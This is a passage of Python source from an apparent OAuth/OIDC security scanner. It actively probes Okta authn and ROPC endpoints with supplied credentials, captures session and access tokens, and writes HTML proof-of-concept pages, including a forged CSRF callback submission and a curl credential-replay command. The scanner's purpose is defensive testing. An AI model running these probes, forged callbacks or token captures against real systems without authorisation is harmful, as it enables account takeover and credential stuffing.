    + "URL: {safe_authz_url}\\n\\n"
    + "The IdP returned HTTP {status_code}, meaning it accepted the request.\\n"
    + "Without state, the app cannot verify that the callback matches a request it initiated.\\n\\n"
    + "Click OK to open the stateless authorize URL."
  );
  window.open("{safe_authz_url}", "_blank");
}});

document.getElementById("btnFakeCallback").addEventListener("click", function() {{
  alert(
    "CSRF \u2014 SIMULATED ATTACKER CALLBACK\\n\\n"
    + "This POSTs a forged callback to:\\n"
    + "  {safe_callback}\\n\\n"
    + "With:\\n"
    + "  code = ATTACKER_FORGED_AUTH_CODE\\n"
    + "  (no state parameter)\\n\\n"
    + "Because the app does not require or validate a state parameter, "
    + "it will accept this callback and create a session for the attacker\\'s account "
    + "in the victim\\'s browser.\\n\\n"
    + "Click OK to submit the forged callback."
  );
  document.getElementById("callbackForm").submit();
}});
</script>

</body>
</html>'''

    def _generate_ropc_poc(
        self,
        target_url: str,
        provider: str,
        authn_url: str,
        username: str,
        authn_status: str,
        session_token: str,
        user_profile: dict,
        response_body: str,
        mfa_blocked: bool = False,
        mfa_factors: list = None,
        client_id: str = None,
    ) -> str:
        """Generate an ROPC / Authn Proof of Concept HTML page."""
        from html import escape
        import json as _json

        safe_target = escape(target_url, quote=True)
        safe_url = escape(authn_url, quote=True)
        safe_user = escape(username, quote=True)
        safe_provider = escape(provider.upper(), quote=True)

        # Determine severity
        if mfa_blocked:
            severity = "HIGH"
            severity_class = "tag-high"
            severity_color = "#f59e0b"
            severity_bg = "#78350f"
            banner_border = "#f59e0b"
            banner_text = "Credentials Valid — MFA Blocks Session"
        else:
            severity = "CRITICAL"
            severity_class = "tag-critical"
            severity_color = "#fca5a5"
            severity_bg = "#7f1d1d"
            banner_border = "#dc2626"
            banner_text = "Authentication Succeeded — Session Token Obtained"

        # Build curl command
        if provider == "okta":
            curl_cmd = (
                f'curl -s -X POST "{authn_url}" \\\n'
                f'  -H "Content-Type: application/json" \\\n'
                f'  -H "Accept: application/json" \\\n'
                f'  -d \'{{"username":"{username}","password":"YOUR_PASSWORD_HERE"}}\''
            )
        else:
            curl_cmd = (
                f'curl -s -X POST "{authn_url}" \\\n'
                f'  -H "Content-Type: application/x-www-form-urlencoded" \\\n'
                f'  -d "grant_type=password&username={username}&password=YOUR_PASSWORD_HERE'
                f'&client_id={escape(client_id or "YOUR_CLIENT_ID", quote=True)}&scope=openid profile"'
            )
        safe_curl = escape(curl_cmd, quote=True)

        # Build response summary (truncated for display)
        try:
            resp_json = _json.loads(response_body)
            # Redact sensitive fields for display
            display_resp = dict(resp_json)
            if "sessionToken" in display_resp:
                tok = display_resp["sessionToken"]
                display_resp["sessionToken"] = tok[:20] + "..." if len(tok) > 20 else tok
            if "access_token" in display_resp:
                tok = display_resp["access_token"]
                display_resp["access_token"] = tok[:20] + "..." if len(tok) > 20 else tok
            if "password" in str(display_resp):
                display_resp.pop("password", None)
            resp_display = _json.dumps(display_resp, indent=2)[:3000]
        except Exception:
            resp_display = escape(response_body[:2000], quote=True)
        safe_resp = escape(resp_display, quote=True)

        # User profile rows
        profile_rows = ""
        if user_profile:
            for key, val in user_profile.items():
                safe_key = escape(str(key), quote=True)
                safe_val = escape(str(val), quote=True)
                profile_rows += f'    <tr><td><code>{safe_key}</code></td><td>{safe_val}</td></tr>\n'

        # MFA factors row
        mfa_info = ""
        if mfa_blocked and mfa_factors:
            factors_str = ", ".join(mfa_factors) if mfa_factors else "unknown"
            mfa_info = f'''
<div class="section" style="border-left-color: #f59e0b;">
  <h3>MFA Factors Enrolled</h3>
  <p>The following MFA factors are required before a session token is issued:</p>
  <p><code>{escape(factors_str, quote=True)}</code></p>
  <p style="margin-top:8px;color:#fbbf24;">Note: Credentials were validated by the server. An attacker can confirm
  valid username/password combinations via this endpoint even without bypassing MFA.</p>
</div>'''

        # Token display
        token_display = ""
        if session_token and not mfa_blocked:
            safe_token_short = escape(session_token[:40] + "..." if len(session_token) > 40 else session_token, quote=True)
            if provider == "okta":
                token_display = f'''
<div class="section" style="border-left-color: #dc2626;">
  <h3>Captured Session Token</h3>
  <pre>{safe_token_short}</pre>
  <p style="margin-top:8px;font-size:12px;color:#94a3b8;">This session token can be exchanged for a full
  session cookie via <code>/api/v1/sessions?token=...</code> or used with the Okta API directly.</p>
</div>'''
            else:
                token_display = f'''
<div class="section" style="border-left-color: #dc2626;">
  <h3>Captured Access Token</h3>
  <pre>{safe_token_short}</pre>
  <p style="margin-top:8px;font-size:12px;color:#94a3b8;">This access token grants API access as the authenticated user.
  Use it in Authorization: Bearer headers to call protected APIs.</p>
</div>'''

        return f'''<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>ROPC/Authn PoC &mdash; {safe_target}</title>
<style>
  * {{ margin: 0; padding: 0; box-sizing: border-box; }}
  body {{ font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
         background: #0f172a; color: #e2e8f0; min-height: 100vh; }}

  .header {{ background: #1e293b; border-bottom: 2px solid {banner_border}; padding: 18px 32px; }}
  .header h1 {{ font-size: 20px; color: {severity_color}; }}
  .header p  {{ font-size: 13px; color: #94a3b8; margin-top: 4px; }}

  .banner {{ margin: 20px 32px; padding: 16px 24px; background: {severity_bg};
             border: 2px solid {banner_border}; border-radius: 8px; text-align: center; }}
  .banner h2 {{ color: {severity_color}; font-size: 18px; }}

  .section {{ margin: 20px 32px; padding: 24px; background: #1e293b;
              border-radius: 8px; border-left: 4px solid #f59e0b; }}
  .section h3 {{ color: #fbbf24; margin-bottom: 12px; font-size: 16px; }}
  .section p, .section li {{ font-size: 13px; line-height: 1.8; color: #cbd5e1; }}
  .section ul, .section ol {{ padding-left: 22px; margin-bottom: 12px; }}
  .section code {{ background: #334155; padding: 2px 6px; border-radius: 4px;
                   font-size: 12px; color: #38bdf8; word-break: break-all; }}
  .section pre {{ background: #0f172a; border: 1px solid #334155; border-radius: 6px;
                  padding: 14px; margin: 10px 0; overflow-x: auto;
                  font-size: 12px; color: #38bdf8; line-height: 1.6; white-space: pre-wrap; }}

  .tag {{ display: inline-block; padding: 2px 8px; border-radius: 4px;
          font-size: 11px; font-weight: 600; }}
  .tag-critical {{ background: #7f1d1d; color: #fca5a5; }}
  .tag-high {{ background: #78350f; color: #fbbf24; }}

  table {{ width: 100%; border-collapse: collapse; margin: 10px 0; }}
  th {{ text-align: left; padding: 8px 12px; background: #0f172a; color: #94a3b8;
       font-size: 12px; border: 1px solid #334155; }}
  td {{ padding: 8px 12px; font-size: 12px; color: #e2e8f0;
       border: 1px solid #334155; word-break: break-all; }}

  .flow-diagram {{ margin: 14px 0; padding: 16px; background: #0f172a;
                   border: 1px solid #334155; border-radius: 6px; }}
  .flow-step {{ display: flex; align-items: center; margin: 6px 0; font-size: 13px; }}
  .flow-num {{ width: 28px; height: 28px; border-radius: 50%; background: #ef4444;
               color: #fff; display: flex; align-items: center; justify-content: center;
               font-size: 12px; font-weight: 700; margin-right: 12px; flex-shrink: 0; }}
  .flow-arrow {{ color: #475569; margin: 0 4px; }}
</style>
</head>
<body>

<div class="header">
  <h1>ROPC / Direct Authentication PoC <span class="tag {severity_class}">{severity}</span></h1>
  <p>Target: <code>{safe_target}</code> | Provider: {safe_provider} | Endpoint: <code>{safe_url}</code></p>
</div>

<div class="banner">
  <h2>{escape(banner_text, quote=True)}</h2>
  <p style="margin-top:8px;color:#94a3b8;font-size:13px;">
    Authenticated as <strong>{safe_user}</strong> &mdash; status: <code>{escape(authn_status, quote=True)}</code>
  </p>
</div>

<div class="section">
  <h3>Vulnerability Description</h3>
  <p>The {"Okta <code>/api/v1/authn</code> endpoint" if provider == "okta" else "ROPC <code>grant_type=password</code> flow"} accepts
  username and password credentials directly via a REST API call. {"No <code>client_id</code> is required." if provider == "okta" else ""}</p>
  <ul>
    <li><strong>CWE-287</strong>: Improper Authentication</li>
    <li><strong>CWE-307</strong>: Improper Restriction of Excessive Authentication Attempts</li>
    <li>Enables <strong>credential stuffing</strong> and <strong>password spraying</strong> attacks at scale</li>
    {"<li>Session token returned <strong>without MFA</strong> — full account takeover with just a password</li>" if not mfa_blocked else "<li>Credentials validated server-side — attackers can <strong>confirm valid passwords</strong> even with MFA</li>"}
  </ul>
</div>

{token_display}

{mfa_info}

{"<div class='section'><h3>User Profile Returned</h3><table><tr><th>Field</th><th>Value</th></tr>" + profile_rows + "</table></div>" if profile_rows else ""}

<div class="section">
  <h3>Reproduce with curl</h3>
  <pre>{safe_curl}</pre>
</div>

<div class="section">
  <h3>Full HTTP Response</h3>
  <pre>{safe_resp}</pre>
</div>

<div class="section" style="border-left-color: #3b82f6;">
  <h3>Attack Flow</h3>
  <div class="flow-diagram">
    <div class="flow-step"><div class="flow-num">1</div> Attacker obtains credentials (phishing, breach dump, guessing)</div>
    <div class="flow-step"><div class="flow-num">2</div> Attacker sends POST to <code>{safe_url}</code> with username + password</div>
    <div class="flow-step"><div class="flow-num">3</div> {"Server validates credentials and returns <code>sessionToken</code>" if provider == "okta" else "Server validates credentials and returns <code>access_token</code>"}</div>
    {"<div class='flow-step'><div class='flow-num'>4</div> MFA challenge returned &mdash; attacker confirms password is valid</div>" if mfa_blocked else "<div class='flow-step'><div class='flow-num'>4</div> Attacker uses token to access protected resources as victim</div>"}
    {"" if mfa_blocked else "<div class='flow-step'><div class='flow-num'>5</div> Full account takeover &mdash; attacker accesses email, APIs, admin panels</div>"}
  </div>
</div>

<div class="section" style="border-left-color: #22c55e;">
  <h3>Remediation</h3>
  <ol>
    {"<li><strong>Enforce MFA</strong> on <code>/api/v1/authn</code> via Okta authentication policies</li>" if provider == "okta" else "<li><strong>Disable ROPC</strong> grant type in the application registration</li>"}
    <li><strong>Rate-limit</strong> authentication endpoints (max 5 attempts per minute per IP)</li>
    <li><strong>Enable account lockout</strong> after repeated failures</li>
    <li><strong>Monitor</strong> for bulk authentication attempts in security logs</li>
    {"<li><strong>Consider disabling</strong> <code>/api/v1/authn</code> if only using Okta as OIDC provider (use /authorize flow only)</li>" if provider == "okta" else "<li><strong>Use interactive flows</strong> (authorization code + PKCE) instead of password-based flows</li>"}
    <li><strong>Deploy Conditional Access</strong> policies requiring compliant devices + MFA</li>
  </ol>
</div>

</body>
</html>'''

    async def _stage_authentication(
        self,
        url: str,
        metadata: ProviderMetadata,
        session: ScanSession,
        progress: ProgressTracker
    ) -> AuthToken:
        """Execute authentication stage."""
        try:
            progress.update_stage(
                ScanStage.AUTHENTICATION, 0.2,
                "Attempting automatic authentication..."
            )
            
            # Attempt authentication
            token = await self.authenticator.authenticate(metadata, url)
            
            if not token:
                raise Exception("All authentication methods failed")
            
            progress.update_stage(
                ScanStage.AUTHENTICATION, 0.7,
                f"Method: {token.method.value if token.method else 'unknown'}"
            )
            
            progress.update_stage(
                ScanStage.AUTHENTICATION, 0.9,
                f"Token acquired: {len(token.access_token)} bytes, expires in {token.expires_in}s"
            )
            
            # Save results
            session.save_stage_result(ScanStage.AUTHENTICATION, token.to_dict())
            session.metadata.auth_method = token.method.value if token.method else None
            session.save_metadata()
            
            return token
            
        except Exception as e:
            logger.error(f"Authentication stage failed: {e}")
            raise
    
    async def _stage_token_analysis(
        self,
        token: AuthToken,
        session: ScanSession,
        progress: ProgressTracker
    ) -> Dict[str, Any]:
        """Execute token analysis stage using full EntraTokenAnalyzer.analyze()."""
        try:
            progress.update_stage(ScanStage.TOKEN_ANALYSIS, 0.2, "Analyzing tokens...")

            analyzer = EntraTokenAnalyzer()
            findings = []
            access_analysis = None
            id_analysis = None

            # Full analysis of access token (includes all 11+ security checks)
            if token.access_token:
                try:
                    access_analysis = analyzer.analyze(token.access_token)
                    progress.update_stage(ScanStage.TOKEN_ANALYSIS, 0.4, "Access token analyzed")

                    # Convert security findings to serializable format
                    for sf in access_analysis.security_findings:
                        findings.append({
                            "type": sf.title.lower().replace(" ", "_"),
                            "severity": sf.severity.value.lower(),
                            "message": sf.description,
                            "recommendation": sf.recommendation,
                            "affected_claim": sf.affected_claim,
                            "token": "access_token",
                        })
                except Exception as e:
                    logger.warning(f"Failed to analyze access token: {e}")
                    findings.append({
                        "type": "access_token_decode_error",
                        "severity": "info",
                        "message": f"Could not decode access token: {e}",
                        "token": "access_token",
                    })

            # Full analysis of ID token
            if token.id_token:
                try:
                    id_analysis = analyzer.analyze(token.id_token)
                    progress.update_stage(ScanStage.TOKEN_ANALYSIS, 0.6, "ID token analyzed")

                    for sf in id_analysis.security_findings:
                        findings.append({
                            "type": sf.title.lower().replace(" ", "_"),
                            "severity": sf.severity.value.lower(),
                            "message": sf.description,
                            "recommendation": sf.recommendation,
                            "affected_claim": sf.affected_claim,
                            "token": "id_token",
                        })
                except Exception as e:
                    logger.warning(f"Failed to analyze ID token: {e}")

            progress.update_stage(
                ScanStage.TOKEN_ANALYSIS, 0.9,
                f"Found {len(findings)} findings"
            )

            # Build result with full analysis data
            result = {
                "access_token": {
                    "header": access_analysis.header.raw if access_analysis else None,
                    "claims": access_analysis.claims.raw if access_analysis else None,
                    "token_type": access_analysis.token_type.value if access_analysis else None,
                    "is_expired": access_analysis.is_expired if access_analysis else None,
                    "time_to_expiry": access_analysis.time_to_expiry if access_analysis else None,
                    "tenant_id": access_analysis.tenant_context.tenant_id if access_analysis else None,
                    "app_id": access_analysis.tenant_context.app_id if access_analysis else None,
                    "scopes": access_analysis.tenant_context.scopes if access_analysis else [],
                    "roles": access_analysis.tenant_context.roles if access_analysis else [],
                } if access_analysis else None,
                "id_token": {
                    "header": id_analysis.header.raw if id_analysis else None,
                    "claims": id_analysis.claims.raw if id_analysis else None,
                    "token_type": id_analysis.token_type.value if id_analysis else None,
                    "is_expired": id_analysis.is_expired if id_analysis else None,
                    "tenant_id": id_analysis.tenant_context.tenant_id if id_analysis else None,
                } if id_analysis else None,
                "findings": findings,
            }

            # Save results
            session.save_stage_result(ScanStage.TOKEN_ANALYSIS, result)

            # Update metadata counts
            for finding in findings:
                sev = finding.get("severity", "info").lower()
                if sev == "critical":
                    session.metadata.critical_findings += 1
                elif sev == "high":
                    session.metadata.high_findings += 1
                elif sev == "medium":
                    session.metadata.medium_findings += 1
                elif sev == "low":
                    session.metadata.low_findings += 1

            session.metadata.total_findings += len(findings)
            session.save_metadata()

            return result

        except Exception as e:
            logger.error(f"Token analysis stage failed: {e}")
            session.save_stage_result(ScanStage.TOKEN_ANALYSIS, {"error": str(e)})
            return {"error": str(e)}
    
    async def _stage_oauth_flow(
        self,
        metadata: ProviderMetadata,
        token: Optional[AuthToken],
        session: ScanSession,
        progress: ProgressTracker
    ) -> Dict[str, Any]:
        """Execute OAuth flow security testing using FlowSecurityTester."""
        try:
            findings = []
            target_url = session.url

            # Static metadata checks (no HTTP requests needed)
            progress.update_stage(ScanStage.OAUTH_FLOW, 0.1, "Checking OAuth metadata...")

            # Check PKCE support from metadata (only if OIDC metadata was actually fetched)
            if metadata.raw_metadata and metadata.authorization_endpoint:
                if "S256" not in metadata.raw_metadata.get("code_challenge_methods_supported", []):
                    findings.append({
                        "type": "pkce_not_supported",
                        "severity": "medium",
                        "message": "PKCE S256 method not listed in provider metadata",
                        "recommendation": "Enable PKCE with S256 for all authorization code flows",
                    })

            # Check for deprecated implicit flow
            if "token" in metadata.response_types_supported:
                findings.append({
                    "type": "implicit_flow_supported",
                    "severity": "medium",
                    "message": "Implicit flow (response_type=token) is supported (deprecated per OAuth 2.1)",
                    "recommendation": "Disable implicit flow and use authorization code flow with PKCE",
                })

            # Check for ROPC grant type
            if "password" in metadata.grant_types_supported:
                findings.append({
                    "type": "ropc_flow_enabled",
                    "severity": "high",
                    "message": "Resource Owner Password Credentials (ROPC) grant type is enabled (deprecated)",
                    "recommendation": "Disable ROPC flow and use interactive auth flows instead",
                    "evidence": f"grant_types_supported includes 'password'",
                    "http_request": {
                        "method": "GET",
                        "url": metadata.raw_metadata.get("_discovery_url", f"{target_url}/.well-known/openid-configuration"),
                    },
                    "http_response": {
                        "grant_types_supported": metadata.grant_types_supported,
                    },
                })

            # ── Active ROPC / Authn probe (requires --username and --password) ──
            ropc_active_attempted = False
            if self.credentials and self.credentials.has_user_credentials():
                progress.update_stage(ScanStage.OAUTH_FLOW, 0.15, "Active ROPC/authn probe...")
                ropc_active_attempted = True

                if metadata.provider == AuthProvider.OKTA:
                    # Okta: POST /api/v1/authn — no client_id needed
                    okta_domain = None
                    if metadata.issuer:
                        from urllib.parse import urlparse as _urlparse
                        okta_domain = _urlparse(metadata.issuer).netloc
                    if not okta_domain and metadata.okta_org:
                        # Fallback: try common suffixes
                        for suffix in ["oktapreview.com", "okta.com", "okta-emea.com"]:
                            candidate = f"{metadata.okta_org}.{suffix}"
                            try:
                                probe = await self.http_client.get(f"https://{candidate}")
                                if probe.status_code < 500:
                                    okta_domain = candidate
                                    break
                            except Exception:
                                continue

                    if okta_domain:
                        authn_url = f"https://{okta_domain}/api/v1/authn"
                        authn_payload = {
                            "username": self.credentials.username,
                            "password": self.credentials.password,
                        }
                        try:
                            import json as _json
                            authn_resp = await self.http_client.post(
                                authn_url,
                                json_data=authn_payload,
                                headers={"Content-Type": "application/json", "Accept": "application/json"},
                            )
                            authn_body = authn_resp.body or ""
                            try:
                                authn_json = _json.loads(authn_body)
                            except (ValueError, TypeError):
                                authn_json = {}

                            authn_status = authn_json.get("status", "")
                            session_token = authn_json.get("sessionToken", "")
                            embedded = authn_json.get("_embedded", {})
                            user_profile = embedded.get("user", {}).get("profile", {})

                            # Redact the password in evidence
                            safe_payload = {"username": self.credentials.username, "password": "***REDACTED***"}

                            if authn_status == "SUCCESS":
                                # Upgrade existing static finding to CRITICAL
                                for f_item in findings:
                                    if f_item.get("type") == "ropc_flow_enabled":
                                        f_item["severity"] = "critical"
                                        f_item["message"] = (
                                            "CRITICAL: Okta /api/v1/authn accepts username+password and returns a session token. "
                                            "Authentication succeeded WITHOUT MFA. An attacker with stolen credentials "
                                            "can obtain full session access via a single API call."
                                        )
                                        f_item["evidence"] = f"status=SUCCESS, sessionToken returned, user={user_profile.get('login', 'N/A')}"
                                        f_item["http_request"] = {"method": "POST", "url": authn_url, "body": safe_payload}
                                        f_item["http_response"] = {
                                            "status_code": authn_resp.status_code,
                                            "status": authn_status,
                                            "sessionToken": session_token[:20] + "..." if len(session_token) > 20 else session_token,
                                            "user_profile": user_profile,
                                        }
                                        break
                                else:
                                    # No static finding existed (ROPC not in grant_types) — create new
                                    findings.append({
                                        "type": "ropc_flow_enabled",
                                        "severity": "critical",
                                        "message": (
                                            "CRITICAL: Okta /api/v1/authn accepts username+password and returns a session token. "
                                            "Authentication succeeded WITHOUT MFA."
                                        ),
                                        "recommendation": "Enforce MFA on all authentication methods. Rate-limit /api/v1/authn. Disable direct authn if not needed.",
                                        "evidence": f"status=SUCCESS, sessionToken returned, user={user_profile.get('login', 'N/A')}",
                                        "http_request": {"method": "POST", "url": authn_url, "body": safe_payload},
                                        "http_response": {
                                            "status_code": authn_resp.status_code,
                                            "status": authn_status,
                                            "sessionToken": session_token[:20] + "..." if len(session_token) > 20 else session_token,
                                            "user_profile": user_profile,
                                        },
                                    })
                                logger.info(f"CRITICAL: Okta authn SUCCESS for {self.credentials.username} — session token obtained")

                                # Generate PoC
                                try:
                                    poc_html = self._generate_ropc_poc(
                                        target_url=session.url,
                                        provider="okta",
                                        authn_url=authn_url,
                                        username=self.credentials.username,
                                        authn_status=authn_status,
                                        session_token=session_token,
                                        user_profile=user_profile,
                                        response_body=authn_body,
                                        mfa_blocked=False,
                                    )
                                    poc_path = session.scan_dir / "ropc-authn-poc.html"
                                    with open(poc_path, "w", encoding="utf-8") as f:
                                        f.write(poc_html)
                                    # Tag finding with PoC
                                    for f_item in findings:
                                        if f_item.get("type") == "ropc_flow_enabled" and f_item.get("severity") == "critical":
                                            f_item["poc_file"] = "ropc-authn-poc.html"
                                            f_item["message"] += " PoC file generated: ropc-authn-poc.html"
                                            break
                                    logger.info(f"ROPC/authn PoC saved to {poc_path}")
                                except Exception as e:
                                    logger.debug(f"Failed to generate ROPC PoC: {e}")

                            elif authn_status in ("MFA_REQUIRED", "MFA_ENROLL", "MFA_CHALLENGE"):
                                # Credentials valid but MFA blocks full access
                                for f_item in findings:
                                    if f_item.get("type") == "ropc_flow_enabled":
                                        f_item["message"] = (
                                            f"Okta /api/v1/authn accepts username+password (status={authn_status}). "
                                            "Credentials are valid but MFA is required. Password-based authentication "
                                            "is still exposed — credential stuffing can validate passwords."
                                        )
                                        f_item["evidence"] = f"status={authn_status}, credentials valid, MFA blocks session token"
                                        f_item["http_request"] = {"method": "POST", "url": authn_url, "body": safe_payload}
                                        f_item["http_response"] = {
                                            "status_code": authn_resp.status_code,
                                            "status": authn_status,
                                            "factors": [fac.get("factorType", "") for fac in embedded.get("factors", [])],
                                        }
                                        break
                                logger.info(f"Okta authn: credentials valid but MFA required ({authn_status})")

                                # Generate PoC even for MFA-blocked
                                try:
                                    mfa_factors = [fac.get("factorType", "") for fac in embedded.get("factors", [])]
                                    poc_html = self._generate_ropc_poc(
                                        target_url=session.url,
                                        provider="okta",
                                        authn_url=authn_url,
                                        username=self.credentials.username,
                                        authn_status=authn_status,
                                        session_token="",
                                        user_profile=user_profile,
                                        response_body=authn_body,
                                        mfa_blocked=True,
                                        mfa_factors=mfa_factors,
                                    )
                                    poc_path = session.scan_dir / "ropc-authn-poc.html"
                                    with open(poc_path, "w", encoding="utf-8") as f:
                                        f.write(poc_html)
                                    for f_item in findings:
                                        if f_item.get("type") == "ropc_flow_enabled":
                                            f_item["poc_file"] = "ropc-authn-poc.html"
                                            break
                                    logger.info(f"ROPC/authn PoC (MFA) saved to {poc_path}")
                                except Exception as e:
                                    logger.debug(f"Failed to generate ROPC PoC (MFA): {e}")

                            elif authn_status == "LOCKED_OUT":
                                for f_item in findings:
                                    if f_item.get("type") == "ropc_flow_enabled":
                                        f_item["evidence"] = f"status=LOCKED_OUT — credentials may be valid but account is locked"
                                        f_item["http_request"] = {"method": "POST", "url": authn_url, "body": safe_payload}
                                        f_item["http_response"] = {"status_code": authn_resp.status_code, "status": authn_status}
                                        break
                                logger.info(f"Okta authn: account locked out")

                            else:
                                # Auth failed (wrong creds, etc.) — keep static finding as-is
                                error_summary = authn_json.get("errorSummary", authn_body[:200])
                                logger.info(f"Okta authn probe: status={authn_status or 'error'}, summary={error_summary[:100]}")

                        except Exception as e:
                            logger.debug(f"Okta authn probe failed: {e}")

                elif metadata.token_endpoint and metadata.client_id:
                    # Entra ID / generic OIDC: ROPC grant_type=password
                    ropc_data = (
                        f"grant_type=password"
                        f"&username={self.credentials.username}"
                        f"&password={self.credentials.password}"
                        f"&client_id={metadata.client_id}"
                        f"&scope=openid profile"
                    )
                    try:
                        import json as _json
                        ropc_resp = await self.http_client.post(
                            metadata.token_endpoint,
                            data=ropc_data,
                            headers={"Content-Type": "application/x-www-form-urlencoded"},
                        )
                        ropc_body = ropc_resp.body or ""
                        try:
                            ropc_json = _json.loads(ropc_body)
                        except (ValueError, TypeError):
                            ropc_json = {}

                        safe_data = f"grant_type=password&username={self.credentials.username}&password=***REDACTED***&client_id={metadata.client_id}&scope=openid profile"
                        access_token = ropc_json.get("access_token", "")

                        if access_token:
                            # Upgrade to CRITICAL
                            for f_item in findings:
                                if f_item.get("type") == "ropc_flow_enabled":
                                    f_item["severity"] = "critical"
                                    f_item["message"] = (
                                        "CRITICAL: ROPC grant_type=password returned an access token. "
                                        "An attacker with stolen credentials can obtain tokens via a single POST request."
                                    )
                                    f_item["evidence"] = f"access_token returned ({len(access_token)} chars), token_type={ropc_json.get('token_type', 'N/A')}"
                                    f_item["http_request"] = {"method": "POST", "url": metadata.token_endpoint, "body": safe_data}
                                    f_item["http_response"] = {
                                        "status_code": ropc_resp.status_code,
                                        "token_type": ropc_json.get("token_type"),
                                        "expires_in": ropc_json.get("expires_in"),
                                        "scope": ropc_json.get("scope"),
                                        "access_token": access_token[:20] + "..." if len(access_token) > 20 else access_token,
                                    }
                                    break
                            else:
                                findings.append({
                                    "type": "ropc_flow_enabled",
                                    "severity": "critical",
                                    "message": "CRITICAL: ROPC grant_type=password returned an access token.",
                                    "recommendation": "Disable ROPC flow. Use interactive auth with MFA.",
                                    "evidence": f"access_token returned ({len(access_token)} chars)",
                                    "http_request": {"method": "POST", "url": metadata.token_endpoint, "body": safe_data},
                                    "http_response": {
                                        "status_code": ropc_resp.status_code,
                                        "token_type": ropc_json.get("token_type"),
                                        "access_token": access_token[:20] + "...",
                                    },
                                })
                            logger.info(f"CRITICAL: ROPC grant returned access token for {self.credentials.username}")

                            # Generate PoC
                            try:
                                poc_html = self._generate_ropc_poc(
                                    target_url=session.url,
                                    provider="entra",
                                    authn_url=metadata.token_endpoint,
                                    username=self.credentials.username,
                                    authn_status="SUCCESS",
                                    session_token=access_token,
                                    user_profile={},
                                    response_body=ropc_body,
                                    mfa_blocked=False,
                                    client_id=metadata.client_id,
                                )
                                poc_path = session.scan_dir / "ropc-authn-poc.html"
                                with open(poc_path, "w", encoding="utf-8") as f:
                                    f.write(poc_html)
                                for f_item in findings:
                                    if f_item.get("type") == "ropc_flow_enabled" and f_item.get("severity") == "critical":
                                        f_item["poc_file"] = "ropc-authn-poc.html"
                                        f_item["message"] += " PoC file generated: ropc-authn-poc.html"
                                        break
                                logger.info(f"ROPC PoC saved to {poc_path}")
                            except Exception as e:
                                logger.debug(f"Failed to generate ROPC PoC: {e}")

                        else:
                            error_desc = ropc_json.get("error_description", ropc_body[:200])
                            logger.info(f"ROPC probe: no access_token, error={ropc_json.get('error', 'unknown')}")

                    except Exception as e:
                        logger.debug(f"ROPC probe failed: {e}")

            # Check for device code flow (phishing risk)
            if (metadata.device_authorization_endpoint or
                "urn:ietf:params:oauth:grant-type:device_code" in metadata.grant_types_supported):
                findings.append({
                    "type": "device_code_flow_enabled",
                    "severity": "medium",
                    "message": (
                        "Device code flow is enabled. This flow can be abused for "
                        "device code phishing attacks where attackers trick users into "
                        "authorizing malicious sessions on attacker-controlled devices."
                    ),
                    "recommendation": (
                        "Restrict device code flow via Conditional Access policies. "
                        "Block device code flow for non-compliant devices and require MFA."
                    ),
                })

            # App registration audit: multi-tenant configuration
            auth_endpoint = metadata.authorization_endpoint or ""
            if "/common/" in auth_endpoint or "/organizations/" in auth_endpoint:
                findings.append({
                    "type": "multi_tenant_endpoint",
                    "severity": "medium",
                    "message": (
                        "Application uses multi-tenant or organizations endpoint, "
                        "accepting tokens from any Azure AD tenant. This increases "
                        "the attack surface for cross-tenant attacks."
                    ),
                    "recommendation": (
                        "Use single-tenant endpoints where possible. If multi-tenant "
                        "is required, implement strict tenant ID validation in your app."
                    ),
                })

            # Check token endpoint auth methods
            auth_methods = metadata.raw_metadata.get("token_endpoint_auth_methods_supported", [])
            if auth_methods and "private_key_jwt" not in auth_methods:
                findings.append({
                    "type": "no_certificate_auth",
                    "severity": "low",
                    "message": (
                        "Token endpoint does not list private_key_jwt authentication. "
                        "Shared secrets are less secure than certificate-based auth."
                    ),
                    "recommendation": (
                        "Use certificate credentials (private_key_jwt) instead of "
                        "client secrets for confidential client applications."
                    ),
                })

            # Active testing with FlowSecurityTester if we have endpoints
            if metadata.authorization_endpoint and metadata.token_endpoint:
                progress.update_stage(ScanStage.OAUTH_FLOW, 0.3, "Running active flow tests...")

                client_id = metadata.client_id or "unknown-client"
                redirect_uri = f"https://localhost/callback"

                try:
                    flow_tester = FlowSecurityTester(
                        client=self.http_client._client,
                        timeout=self.http_client.timeout,
                        verify_ssl=self.http_client.verify_ssl,
                    )

                    flow_analysis = await flow_tester.test_complete_flow(
                        authorization_endpoint=metadata.authorization_endpoint,
                        token_endpoint=metadata.token_endpoint,
                        client_id=client_id,
                        redirect_uri=redirect_uri,
                        scope="openid profile",
                    )

                    progress.update_stage(ScanStage.OAUTH_FLOW, 0.8, "Processing flow test results...")

                    # Convert FlowSecurityTester findings to our format
                    for test_result in flow_analysis.flow_tests:
                        if not test_result.passed:
                            finding_dict = {
                                "type": test_result.vulnerability.value if test_result.vulnerability else "flow_test_failure",
                                "severity": test_result.severity.value.lower(),
                                "message": test_result.description,
                                "recommendation": test_result.recommendation,
                                "test_name": test_result.test_name,
                                "evidence": test_result.evidence,
                            }
                            findings.append(finding_dict)

                            # Generate PoC for open redirect findings
                            vuln_value = test_result.vulnerability.value if test_result.vulnerability else ""
                            if vuln_value == "open_redirect" and test_result.evidence:
                                try:
                                    vuln_redirects = test_result.evidence.get("vulnerable_redirects", [])
                                    if vuln_redirects:
                                        poc_name = "open-redirect-poc.html"
                                        poc_path = session.scan_dir / poc_name
                                        poc_html = self._generate_open_redirect_poc(
                                            target_url=session.url,
                                            auth_endpoint=metadata.authorization_endpoint,
                                            client_id=client_id,
                                            redirect_uri=redirect_uri,
                                            vulnerable_redirects=vuln_redirects,
                                        )
                                        with open(poc_path, "w", encoding="utf-8") as f:
                                            f.write(poc_html)
                                        finding_dict["poc_file"] = poc_name
                                        finding_dict["message"] += f" PoC file generated: {poc_name}"
                                        logger.info(f"Open redirect PoC saved to {poc_path}")
                                except Exception as e:
                                    logger.debug(f"Failed to generate open redirect PoC: {e}")

                            # Generate PoC for CSRF no-state findings
                            elif vuln_value == "csrf_no_state" and test_result.evidence:
                                try:
                                    authz_url = test_result.evidence.get("url", "")
                                    status = test_result.evidence.get("status_code", 0)
                                    if authz_url:
                                        poc_name = "csrf-no-state-poc.html"
                                        poc_path = session.scan_dir / poc_name
                                        poc_html = self._generate_csrf_no_state_poc(
                                            target_url=session.url,
                                            auth_endpoint=metadata.authorization_endpoint,
                                            client_id=client_id,
                                            redirect_uri=redirect_uri,
                                            authorize_url_no_state=authz_url,
                                            status_code=status,
                                        )
                                        with open(poc_path, "w", encoding="utf-8") as f:
